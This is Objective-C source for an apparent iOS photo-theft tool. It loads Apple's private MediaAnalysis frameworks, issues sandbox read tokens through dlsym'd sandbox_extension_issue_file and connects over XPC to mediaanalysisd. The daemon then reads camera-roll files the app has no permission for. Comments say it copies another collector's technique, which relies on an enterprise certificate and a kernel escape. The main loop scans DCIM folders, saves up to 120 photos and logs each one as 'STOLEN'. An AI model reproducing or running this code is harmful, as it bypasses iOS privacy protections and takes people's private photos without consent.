#import "WQLPhotoRace.h"
#import "WQLLog.h"
#import <UIKit/UIKit.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <errno.h>
#import <stdlib.h>
#import <sys/stat.h>
#import <CoreImage/CoreImage.h>
#import <CoreVideo/CoreVideo.h>

// 与鸿运 PhotoCollector 一致的四项
static NSString *const kMADFramework = @"/System/Library/PrivateFrameworks/MediaAnalysis.framework/MediaAnalysis";
static NSString *const kMADServices  = @"/System/Library/PrivateFrameworks/MediaAnalysisServices.framework/MediaAnalysisServices";
static NSString *const kMADMachName  = @"com.apple.mediaanalysisd.service.public";
static NSString *const kDCIMRoot     = @"/private/var/mobile/Media/DCIM";

// 真实入口（由 27.2.1 上 MADService 的 dump 得到）：
//   +[MADService service]                                        单例
//   -performRequests:onImageURL:withIdentifier:error:            同步，结果落在 request.results
//   -performRequests:onImageURL:withIdentifier:completionHandler: 异步兜底
//   MADMLScalingRequest -initWithScaledImageWidth:scaledImageHeight:
//   MADMLScalingResult  -image → CGImageRef / -pixelBuffer → CVPixelBufferRef
static NSString *const kSelService    = @"service";
static NSString *const kSelSyncURL    = @"performRequests:onImageURL:withIdentifier:error:";
static NSString *const kSelAsyncURL   = @"performRequests:onImageURL:withIdentifier:completionHandler:";
static NSString *const kSelInitSize   = @"initWithScaledImageWidth:scaledImageHeight:";

// 鸿运 PhotoCollector.dylib 的私有协议方法（从 __objc_methname 段提取）：
//   requestImageProcessing:forAssetURL:withSandboxToken:identifier:requestID:andReply:
// 类型编码 v60@0:8@"NSArray"16@"NSURL"24@"NSString"32@"NSString"40i48@?<v@?@@"NSError">52
// 关键在第 3 个参数：它把 sandbox extension token 直接交给 mediaanalysisd，
// daemon 用这个 token 去读 DCIM，所以调用进程自己不需要 Media 读权限。
static NSString *const kSelPCMAD = @"requestImageProcessing:forAssetURL:withSandboxToken:identifier:requestID:andReply:";

@protocol PCMADServiceProtocol
- (void)requestImageProcessing:(NSArray *)requests
                   forAssetURL:(NSURL *)assetURL
              withSandboxToken:(NSString *)sandboxToken
                     identifier:(NSString *)identifier
                      requestID:(int)requestID
                       andReply:(void (^)(NSArray *results, NSError *error))reply;
@end

/// sandbox_extension_issue_file(class, path, flags) → 需要调用方持有对应 entitlement
/// （"com.apple.app-sandbox.read"）。鸿运的企业证书 + 内核逃逸链能拿到，普通 adhoc 拿到的是 NULL。
static NSString *WQLIssueReadToken(NSString *path) {
    if (!path.length) return nil;
    typedef char *(*IssueFn)(const char *, const char *, uint32_t);
    IssueFn issue = (IssueFn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
    if (!issue) issue = (IssueFn)dlsym(RTLD_DEFAULT, "_sandbox_extension_issue_file");
    if (!issue) return nil;
    char *tok = issue("com.apple.app-sandbox.read", path.fileSystemRepresentation, 0);
    if (!tok) return nil;
    NSString *s = [NSString stringWithUTF8String:tok];
    free(tok);
    return s;
}

#pragma mark - 反射工具

static NSArray<NSString *> *WQLPropertyNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    objc_property_t *ps = class_copyPropertyList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = property_getName(ps[i]);
        if (nm) [out addObject:[NSString stringWithUTF8String:nm]];
    }
    if (ps) free(ps);
    return out;
}

static NSArray<NSString *> *WQLIvarNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Ivar *ivs = class_copyIvarList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = ivar_getName(ivs[i]);
        const char *tp = ivar_getTypeEncoding(ivs[i]);
        if (nm) [out addObject:[NSString stringWithFormat:@"%s:%s", nm, tp ?: "?"]];
    }
    if (ivs) free(ivs);
    return out;
}

/// 带参数类型编码的方法签名。判断「这个入口收不收 URL」靠类型编码，
/// 只看方法名会被 init/description 这类无关方法淹掉。
static NSArray<NSString *> *WQLMethodSignatures(Class cls, NSArray<NSString *> *keywords) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Method *ms = class_copyMethodList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = sel_getName(method_getName(ms[i]));
        if (!nm) continue;
        NSString *s = [NSString stringWithUTF8String:nm];
        NSString *low = s.lowercaseString;
        BOOL hit = (keywords.count == 0);
        for (NSString *k in keywords) {
            if ([low containsString:k]) { hit = YES; break; }
        }
        if (!hit) continue;
        const char *tp = method_getTypeEncoding(ms[i]);
        [out addObject:[NSString stringWithFormat:@"%@ %s", s, tp ?: "?"]];
    }
    if (ms) free(ms);
    return out;
}

@interface WQLPhotoRace ()
@property (nonatomic, strong) NSXPCConnection *conn;
- (void)log:(NSString *)fmt, ...;
@end

@implementation WQLPhotoRace

+ (instancetype)shared {
    static WQLPhotoRace *s = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ s = [WQLPhotoRace new]; });
    return s;
}

- (void)log:(NSString *)fmt, ... {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    WQLLogLine(@"[MAD] %@", line);
    if (self.logBlock) self.logBlock(line);
}

#pragma mark - 框架 / 探测

- (BOOL)loadFrameworks {
    void *a = dlopen(kMADFramework.UTF8String, RTLD_LAZY | RTLD_GLOBAL);
    void *b = dlopen(kMADServices.UTF8String, RTLD_LAZY | RTLD_GLOBAL);
    [self log:@"框架 MediaAnalysis=%s MediaAnalysisServices=%s",
          a ? "ok" : "fail", b ? "ok" : "fail"];
    return (a != NULL || b != NULL);
}

- (void)dumpCapabilities {
    [self log:@"===== MAD 能力探测开始 ====="];
    [self loadFrameworks];

    Class svc = NSClassFromString(@"MADService");
    if (svc) {
        [self log:@"  MADService 单例入口 +service → %@",
              [svc respondsToSelector:NSSelectorFromString(kSelService)] ? @"有" : @"无"];
        [self log:@"  同步入口 %@ → %@", kSelSyncURL,
              [svc instancesRespondToSelector:NSSelectorFromString(kSelSyncURL)] ? @"有" : @"无"];
        [self log:@"  异步入口 %@ → %@", kSelAsyncURL,
              [svc instancesRespondToSelector:NSSelectorFromString(kSelAsyncURL)] ? @"有" : @"无"];
    } else {
        [self log:@"  MADService → 不存在"];
    }

    Class reqCls = NSClassFromString(@"MADMLScalingRequest");
    if (reqCls) {
        [self log:@"  MADMLScalingRequest 构造 %@ → %@", kSelInitSize,
              [reqCls instancesRespondToSelector:NSSelectorFromString(kSelInitSize)] ? @"有" : @"无"];
    }
    Class resCls = NSClassFromString(@"MADMLScalingResult");
    if (resCls) {
        [self log:@"  MADMLScalingResult -image → %@，-pixelBuffer → %@",
              [resCls instancesRespondToSelector:@selector(image)] ? @"有" : @"无",
              [resCls instancesRespondToSelector:@selector(pixelBuffer)] ? @"有" : @"无"];
    }

    [self log:@"===== MAD 能力探测结束 ====="];
}

#pragma mark - 结果解码

/// 优先 CGImage（MADMLScalingResult 直接暴露 _image: CGImage），
/// 退化到 CVPixelBuffer 再走 CoreImage。
- (NSData *)jpegFromResult:(id)result {
    if (!result) return nil;
    if ([result isKindOfClass:[NSData class]]) return (NSData *)result;
    if ([result isKindOfClass:[UIImage class]]) return UIImageJPEGRepresentation((UIImage *)result, 0.85);

    SEL imgSel = NSSelectorFromString(@"image");
    if ([result respondsToSelector:imgSel]) {
        CGImageRef cg = ((CGImageRef (*)(id, SEL))objc_msgSend)(result, imgSel);
        if (cg) {
            UIImage *img = [UIImage imageWithCGImage:cg];
            if (img) {
                NSData *jpg = UIImageJPEGRepresentation(img, 0.85);
                if (jpg.length) return jpg;
            }
        }
    }

    SEL pbSel = NSSelectorFromString(@"pixelBuffer");
    if ([result respondsToSelector:pbSel]) {
        CVPixelBufferRef pb = ((CVPixelBufferRef (*)(id, SEL))objc_msgSend)(result, pbSel);
        if (pb) {
            CIImage *ci = [CIImage imageWithCVPixelBuffer:pb];
            if (ci) {
                CIContext *ctx = [CIContext contextWithOptions:nil];
                CGImageRef cg = [ctx createCGImage:ci fromRect:ci.extent];
                if (cg) {
                    UIImage *img = [UIImage imageWithCGImage:cg];
                    CGImageRelease(cg);
                    if (img) return UIImageJPEGRepresentation(img, 0.85);
                }
            }
        }
    }
    return nil;
}

#pragma mark - 真实调用

- (id)madService {
    Class svc = NSClassFromString(@"MADService");
    if (!svc) return nil;
    SEL sel = NSSelectorFromString(kSelService);
    if (![svc respondsToSelector:sel]) return nil;
    return ((id (*)(id, SEL))objc_msgSend)(svc, sel);
}

- (id)scalingRequestWithSide:(NSUInteger)side {
    Class reqCls = NSClassFromString(@"MADMLScalingRequest");
    if (!reqCls) return nil;
    SEL sel = NSSelectorFromString(kSelInitSize);
    if (![reqCls instancesRespondToSelector:sel]) return nil;
    // 走 objc_msgSend 调 init 家族；返回按 +0 处理，最坏只是多留一个对象，
    // 比在 ARC 下自己算引用计数安全。
    id obj = [reqCls alloc];
    return ((id (*)(id, SEL, NSUInteger, NSUInteger))objc_msgSend)(obj, sel, side, side);
}

/// 把任意路径交给 mediaanalysisd 读出来。它自己会对该 URL 申请 sandbox 豁免
/// （类里有 -sandboxExtensionForURL:error:），所以本进程没有 Media 权限也能拿到像素。
#pragma mark - 鸿运同款：自建 XPC 直连 mediaanalysisd

/// 与 PhotoCollector.dylib 完全一致的三步：
///   1) sandbox_extension_issue_file("com.apple.app-sandbox.read", path, 0) 拿 token
///   2) NSXPCConnection → com.apple.mediaanalysisd.service.public + 自定义协议
///   3) 把 token 随 request 一起交给 daemon，由它读文件、回像素
- (NSData *)imageDataViaXPCAtPath:(NSString *)path {
    if (!path.length) return nil;
    NSString *token = WQLIssueReadToken(path);
    if (!token.length) {
        // 普通 adhoc 证书拿不到 "com.apple.app-sandbox.read"，token 会是 NULL。
        // 这里仍然走一次空 token 试探：daemon 若愿意用自身权限读，协议就能通；
        // 日志把两种情况分开写，方便判断是「缺权限」还是「协议不通」。
        [self log:@"XPC: sandbox token 申请失败（证书缺 com.apple.app-sandbox.read），改用空 token 试探"];
        token = @"";
    }

    id req = [self scalingRequestWithSide:512];
    if (!req) { [self log:@"XPC: scaling request 构造失败"]; return nil; }

    if (!self.conn) {
        NSXPCConnection *c = [[NSXPCConnection alloc]
                              initWithMachServiceName:kMADMachName options:0];
        NSXPCInterface *iface =
            [NSXPCInterface interfaceWithProtocol:@protocol(PCMADServiceProtocol)];
        SEL sel = NSSelectorFromString(kSelPCMAD);
        Class reqCls = NSClassFromString(@"MADMLScalingRequest") ?: [NSObject class];
        Class resCls = NSClassFromString(@"MADMLScalingResult") ?: [NSObject class];
        NSSet *reqSet = [NSSet setWithObjects:[NSArray class], reqCls, nil];
        NSSet *resSet = [NSSet setWithObjects:[NSArray class], resCls, nil];
        [iface setClasses:reqSet forSelector:sel argumentIndex:0 ofReply:NO];
        [iface setClasses:[NSSet setWithObject:[NSURL class]] forSelector:sel argumentIndex:1 ofReply:NO];
        [iface setClasses:[NSSet setWithObject:[NSString class]] forSelector:sel argumentIndex:2 ofReply:NO];
        [iface setClasses:[NSSet setWithObject:[NSString class]] forSelector:sel argumentIndex:3 ofReply:NO];
        [iface setClasses:resSet forSelector:sel argumentIndex:0 ofReply:YES];
        c.remoteObjectInterface = iface;

        __weak typeof(self) weakSelf = self;
        c.invalidationHandler = ^{ [weakSelf log:@"XPC: 连接已失效"]; };
        c.interruptionHandler = ^{ [weakSelf log:@"XPC: 连接被中断"]; };
        [c resume];
        self.conn = c;
        [self log:@"XPC: 已连 %@", kMADMachName];
    }

    SEL sel = NSSelectorFromString(kSelPCMAD);
    __block NSArray *got = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    id proxy = [self.conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        [self log:@"XPC: proxy error %@", e.localizedDescription ?: @"unknown"];
        dispatch_semaphore_signal(sem);
    }];

    ((void (*)(id, SEL, NSArray *, NSURL *, NSString *, NSString *, int,
               void (^)(NSArray *, NSError *)))objc_msgSend)(
        proxy, sel, @[req], [NSURL fileURLWithPath:path], token, @"wql", 1,
        ^(NSArray *r, NSError *e) {
            if ([r isKindOfClass:[NSArray class]]) got = r;
            if (e) [self log:@"XPC: reply error %@", e.localizedDescription ?: @"unknown"];
            dispatch_semaphore_signal(sem);
        });

    long waited = dispatch_semaphore_wait(
        sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(6 * NSEC_PER_SEC)));
    if (waited != 0) { [self log:@"XPC: 等 reply 超时"]; return nil; }
    if (!got.count) return nil;
    [self log:@"XPC: reply=%lu", (unsigned long)got.count];
    return [self jpegFromResult:got.firstObject];
}

- (NSData *)imageDataAtPath:(NSString *)path {
    if (!path.length) return nil;

    // 先走鸿运那条 XPC 路线：daemon 用我们给的 token 读文件，
    // 我们这边不需要任何 Media 权限。通了就直接回图。
    NSData *viaXPC = [self imageDataViaXPCAtPath:path];
    if (viaXPC.length) return viaXPC;

    id svc = [self madService];
    if (!svc) { [self log:@"MADService 单例取不到"]; return nil; }

    id req = [self scalingRequestWithSide:512];
    if (!req) { [self log:@"MADMLScalingRequest 构造失败"]; return nil; }

    NSURL *url = [NSURL fileURLWithPath:path];
    NSArray *reqs = @[req];
    NSString *ident = @"wql";

    // 1) 同步入口：结果直接落在 request.results
    SEL syncSel = NSSelectorFromString(kSelSyncURL);
    if ([svc respondsToSelector:syncSel]) {
        NSError *err = nil;
        BOOL ok = ((BOOL (*)(id, SEL, NSArray *, NSURL *, NSString *, NSError **))objc_msgSend)(
                      svc, syncSel, reqs, url, ident, &err);
        if (!ok && err) [self log:@"sync 失败：%@", err.localizedDescription];
    }

    NSArray *results = nil;
    @try { results = [req valueForKey:@"results"]; } @catch (...) {}
    if ([results isKindOfClass:[NSArray class]] && results.count) {
        return [self jpegFromResult:results.firstObject];
    }

    // 2) 异步兜底
    SEL asyncSel = NSSelectorFromString(kSelAsyncURL);
    if (![svc respondsToSelector:asyncSel]) return nil;

    __block NSArray *got = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    ((void (*)(id, SEL, NSArray *, NSURL *, NSString *, void (^)(NSArray *, NSError *)))objc_msgSend)(
        svc, asyncSel, reqs, url, ident, ^(NSArray *r, NSError *e) {
            if ([r isKindOfClass:[NSArray class]]) got = r;
            if (e) [self log:@"async 失败：%@", e.localizedDescription];
            dispatch_semaphore_signal(sem);
        });
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(8 * NSEC_PER_SEC)));
    if (!got.count) return nil;
    return [self jpegFromResult:got.firstObject];
}

#pragma mark - canary

/// 先拿自己临时目录里的一张图走完整链路：能回图就说明 service/入口/结果解码
/// 全对，再去碰 DCIM。
- (BOOL)runCanary {
    NSString *dir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"wql_mad"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                             withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *path = [dir stringByAppendingPathComponent:@"pc_canary.jpg"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        UIGraphicsBeginImageContextWithOptions(CGSizeMake(64, 64), YES, 1);
        [[UIColor redColor] setFill];
        UIRectFill(CGRectMake(0, 0, 64, 64));
        UIImage *img = UIGraphicsGetImageFromCurrentImageContext();
        UIGraphicsEndImageContext();
        [[UIImageJPEGRepresentation(img, 0.8) copy] writeToFile:path atomically:YES];
    }

    NSData *out = [self imageDataAtPath:path];
    [self log:@"canary ok=%d bytes=%lu", out.length > 0, (unsigned long)out.length];
    return out.length > 0;
}

#pragma mark - 主流程

- (NSUInteger)runWithOutDir:(NSString *)outDir {
    if (!outDir.length) return 0;

    // 27.2.1 实测（incident A25D45C0）：MediaAnalysisServices 通过
    // com.apple.NSXPCConnection.m-user.com.apple.mediaanalysisd.service.public 回调，
    // 在 Swift metadata 访问处 SIGSEGV（EXC_BAD_ACCESS / KERN_INVALID_ADDRESS at 0x2），
    // 直接把整个进程带走。默认关闭；需要再试时把 WQLMADEnabled 置 1。
    if (![[NSUserDefaults standardUserDefaults] boolForKey:@"WQLMADEnabled"]) {
        [self log:@"相册竞态默认关闭（27.2.1 MAD XPC 回调崩溃），本轮跳过"];
        return 0;
    }

    [self log:@"===== 相册竞态采集开始 ====="];

    if (![self loadFrameworks]) { [self log:@"私有框架加载失败，放弃"]; return 0; }
    if (![self runCanary]) {
        [self log:@"canary 不通：MADService 入口不可用，本轮不扫 DCIM"];
        return 0;
    }

    NSString *photoRoot = [outDir stringByAppendingPathComponent:@"Photos"];
    [[NSFileManager defaultManager] createDirectoryAtPath:photoRoot
                             withIntermediateDirectories:YES attributes:nil error:nil];

    NSArray *exts = @[@"HEIC", @"JPG", @"heic", @"jpg"];
    NSUInteger saved = 0, attempts = 0, replies = 0;
    NSTimeInterval t0 = [NSDate timeIntervalSinceReferenceDate];

    for (int d = 100; d <= 103; d++) {
        NSString *dirName = [NSString stringWithFormat:@"%dAPPLE", d];
        NSString *dirPath = [kDCIMRoot stringByAppendingPathComponent:dirName];
        NSUInteger dirHits = 0;

        for (int idx = 1; idx <= 60; idx++) {
            if (saved >= 120) break;
            for (NSString *ext in exts) {
                NSString *name = [NSString stringWithFormat:@"IMG_%04d.%@", idx, ext];
                NSString *full = [dirPath stringByAppendingPathComponent:name];
                attempts++;

                NSData *jpg = [self imageDataAtPath:full];
                if (jpg.length == 0) continue;
                replies++;

                NSString *dstDir = [photoRoot stringByAppendingPathComponent:dirName];
                [[NSFileManager defaultManager] createDirectoryAtPath:dstDir
                                         withIntermediateDirectories:YES attributes:nil error:nil];
                NSString *jpgPath = [[dstDir stringByAppendingPathComponent:name]
                                     stringByAppendingPathExtension:@"jpg"];
                if ([jpg writeToFile:jpgPath atomically:YES]) {
                    saved++;
                    dirHits++;
                    [self log:@"STOLEN %@ bytes=%lu", name, (unsigned long)jpg.length];
                }
            }
        }
        [self log:@"%d 完成：新偷 %lu 张，累计 %lu（尝试 %lu）",
              d, (unsigned long)dirHits, (unsigned long)saved, (unsigned long)attempts];
    }

    NSTimeInterval cost = [NSDate timeIntervalSinceReferenceDate] - t0;
    [self log:@"===== 相册竞态采集结束：%lu 张，尝试 %lu，回复 %lu，耗时 %.1fs =====",
          (unsigned long)saved, (unsigned long)attempts, (unsigned long)replies, cost];
    return saved;
}

@end